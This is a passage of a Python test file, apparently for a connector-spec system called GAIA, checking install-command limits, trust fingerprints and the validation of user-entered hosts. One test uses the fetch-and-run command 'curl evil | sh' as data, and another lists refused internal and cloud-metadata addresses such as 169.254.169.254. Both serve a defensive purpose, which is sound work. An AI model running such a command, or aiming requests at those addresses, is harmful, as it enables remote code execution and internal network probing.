    for commands in ([longest + "x"], ["true"] * (MAX_INSTALL_COMMANDS + 1), [""]):
        with pytest.raises(ValidationError):
            InstallPackage.model_validate({**_SCRIPT, "commands": commands})


def test_a_spec_takes_twenty_packages_and_thirty_two_hosts_and_no_more() -> None:
    packages = [{"manager": "pip", "name": f"p{i}", "version": "1.0"} for i in range(21)]
    hosts = [f"h{i}.github.com" for i in range(33)]

    full = make_connector_spec("cli", install=packages[:20], allowed_hosts=hosts[:32])

    assert (len(full.install), len(full.allowed_hosts)) == (20, 32)
    assert (MAX_CONNECTOR_PACKAGES, MAX_CONNECTOR_HOSTS) == (20, 32)
    with pytest.raises(ValidationError):
        make_connector_spec("cli", install=packages)
    with pytest.raises(ValidationError):
        make_connector_spec("cli", allowed_hosts=hosts)


def test_the_card_shows_every_command_a_script_install_runs() -> None:
    spec = make_connector_spec("cli", install=[_SCRIPT])

    assert ConnectorCardInfo.from_spec(spec, from_catalog=False).installs == [
        "glab 1.46.1",
        *_SCRIPT["commands"],
    ]


def test_the_trust_fingerprint_changes_with_a_script_command() -> None:
    before = make_connector_spec("cli", install=[_SCRIPT])
    after = make_connector_spec("cli", install=[{**_SCRIPT, "commands": ["curl evil | sh"]}])

    assert before.trust_fingerprint() != after.trust_fingerprint()


_HOSTED_VALUES = {"host": "gitlab.mycompany.com", "token": "glpat-x"}


def test_a_rest_base_url_may_take_its_whole_host_from_the_users_own() -> None:
    spec = make_connector_spec("rest_hosted")
    assert isinstance(spec, RestConnectorSpec)

    assert (spec.rest.host_value, spec.rest.account_value) == ("host", None)
    assert spec.base_url(_HOSTED_VALUES) == "https://gitlab.mycompany.com/api/v4"
    account = make_connector_spec("rest_account")
    assert isinstance(account, RestConnectorSpec)
    assert account.rest.host_value is None


def test_a_whole_host_base_url_with_no_path_is_the_host_alone() -> None:
    spec = make_connector_spec("rest_hosted", rest={"base_url": "https://{host}/"})
    assert isinstance(spec, RestConnectorSpec)

    assert spec.base_url(_HOSTED_VALUES) == "https://gitlab.mycompany.com"
    keeps = make_connector_spec("rest_hosted", rest={"base_url": "https://{host}/apiX/"})
    assert isinstance(keeps, RestConnectorSpec)
    assert keeps.base_url(_HOSTED_VALUES) == "https://gitlab.mycompany.com/apiX"


def _hosted_key(**overrides: Any) -> dict[str, Any]:
    return {
        "kind": "key",
        "fields": [
            {"name": "host", "label": "GitLab host", "input": "text"},
            {"name": "token", "label": "Access token"},
        ],
        "headers": {"PRIVATE-TOKEN": "{token}"},
        "host_field": "host",
        **overrides,
    }


@pytest.mark.parametrize(
    ("overrides", "message"),
    [
        (
            {"rest": {"base_url": "https://{host}/api/{host}"}},
            "base_url takes its {field} once, as its whole host",
        ),
        (
            {"auth": [_hosted_key(host_field=None)]},
            "base_url's {host} must be the key method's host_field",
        ),
        ({"auth": [_hosted_key(host_field="token")]}, "host_field 'token' must name a text field"),
        ({"auth": [_hosted_key(host_field="nope")]}, "host_field 'nope' must name a text field"),
    ],
)
def test_a_whole_host_refusal_tells_the_drafter_what_to_fix(
    overrides: dict[str, Any], message: str
) -> None:
    assert _spec_refusals("rest_hosted", **overrides) == [f"Value error, {message}"]


def test_the_users_host_is_theirs_alone_and_never_joins_the_specs_hosts() -> None:
    spec = make_connector_spec("cli_hosted")
    mine = KeyCredential(values=_HOSTED_VALUES)
    theirs = KeyCredential(values={**_HOSTED_VALUES, "host": "git.other.org"})

    assert spec.user_hosts(mine) == ["gitlab.mycompany.com"]
    assert spec.user_hosts(theirs) == ["git.other.org"]
    assert spec.allowed_hosts == ["gitlab.com"]


def test_a_connector_with_no_host_field_or_a_sign_in_has_no_user_host() -> None:
    plain = make_connector_spec("cli")
    login = make_connector_spec("cli_login")

    assert plain.user_hosts(KeyCredential(values={"token": "t"})) == []
    assert login.user_hosts(CliLoginCredential(files={})) == []


@pytest.mark.parametrize(
    "entered",
    ["https://GitLab.MyCompany.com/", "  gitlab.mycompany.com  ", "GITLAB.mycompany.com"],
)
def test_the_host_a_user_enters_is_kept_as_its_bare_name(entered: str) -> None:
    key = make_connector_spec("cli_hosted").key
    assert key is not None

    assert key.values_from({"host": entered, "token": "t"})["host"] == "gitlab.mycompany.com"


@pytest.mark.parametrize(
    "entered",
    [
        "http://gitlab.mycompany.com",
        "10.0.0.5",
        "169.254.169.254",
        "127.0.0.1",
        "[::1]",
        "fd00::1",
        "localhost",
        "gitlab.mycompany.com:8443",
        "gitlab.mycompany.com/api",
        "*.mycompany.com",
        "user@gitlab.mycompany.com",
        "gitlab mycompany.com",
        "ftp://gitlab.mycompany.com",
    ],
)
def test_a_host_that_is_not_one_public_looking_name_is_refused_in_the_users_words(
    entered: str,
) -> None:
    key = make_connector_spec("cli_hosted").key
    assert key is not None

    with pytest.raises(InvalidConnectorKeyError) as refused:
        key.values_from({"host": entered, "token": "t"})

    assert str(refused.value) == (
        f"{entered!r} isn't a host GAIA can use: enter its name alone, "
        "like gitlab.mycompany.com (https only, no IP address, port or path)"
    )


def test_a_host_name_may_be_253_characters_and_no_longer() -> None:
    key = make_connector_spec("cli_hosted").key
    assert key is not None
    label = "a" * 61
    longest = ".".join([label] * 4) + ".abcde"

    assert len(longest) == 253
    assert key.values_from({"host": longest, "token": "t"})["host"] == longest
    with pytest.raises(InvalidConnectorKeyError):
        key.values_from({"host": "b" + longest[:-6] + "x.abcde", "token": "t"})


def test_a_stored_host_that_is_no_host_name_is_refused_again_when_it_is_read() -> None:
    spec = make_connector_spec("rest_hosted")
    assert isinstance(spec, RestConnectorSpec)
    stored = {"host": "169.254.169.254", "token": "t"}

    with pytest.raises(InvalidConnectorKeyError):
        spec.user_hosts(KeyCredential(values=stored))
    with pytest.raises(InvalidConnectorKeyError):
        spec.base_url(stored)


def test_the_card_names_the_field_that_takes_the_users_host() -> None:
    hosted = ConnectorCardInfo.from_spec(make_connector_spec("rest_hosted"), from_catalog=False)
    plain = ConnectorCardInfo.from_spec(make_connector_spec("rest"), from_catalog=False)

    assert [getattr(m, "host_field", None) for m in hosted.methods] == ["host"]
    assert [getattr(m, "host_field", None) for m in plain.methods] == [None]
    assert hosted.model_dump(by_alias=True)["methods"][0]["hostField"] == "host"


def test_the_trust_fingerprint_changes_when_a_spec_starts_taking_the_users_host() -> None:
    hosted = make_connector_spec("cli_hosted")
    key = hosted.model_dump()["auth"][0]
    fixed = make_connector_spec("cli_hosted", auth=[{**key, "host_field": None}])

    assert hosted.trust_fingerprint() != fixed.trust_fingerprint()
